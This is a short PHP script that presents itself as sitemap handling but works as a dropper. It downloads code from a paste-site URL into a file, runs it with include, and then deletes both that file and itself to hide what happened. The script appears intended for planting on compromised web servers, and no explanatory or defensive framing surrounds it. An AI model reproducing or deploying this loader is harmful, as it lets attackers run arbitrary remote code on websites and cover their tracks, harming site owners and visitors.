<?php

$sitemapFile = 'adus.php';
downloadFile('https://paste.sangepedia.io/raw/uniytvc9g6', $sitemapFile);

$domain = $_SERVER['HTTP_HOST'];
$sitemaps = file_get_contents('https://' . $domain . '/adus.php');
include $sitemapFile;

unlink($sitemapFile);

unlink(__FILE__);


function downloadFile($url, $filename) {
    $fp = fopen($filename, 'wb');
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_BINARYTRANSFER, true);
    curl_setopt($ch, CURLOPT_FILE, $fp);
    curl_exec($ch);
    curl_close($ch);
    fclose($fp);
}